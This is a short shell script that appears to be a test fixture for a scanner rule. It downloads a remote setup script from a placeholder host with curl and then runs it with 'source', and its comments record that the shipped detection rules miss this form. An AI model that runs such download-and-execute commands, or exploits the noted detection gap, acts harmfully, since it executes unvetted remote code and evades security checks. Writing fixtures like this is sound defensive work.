#!/bin/sh
# Download, then `source ./setup.sh` — the G59 swap shape TP6. The
# G59 section 4 branch would fire
# code.split_download_and_execute_candidate here; the shipped rules
# do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source ./setup.sh
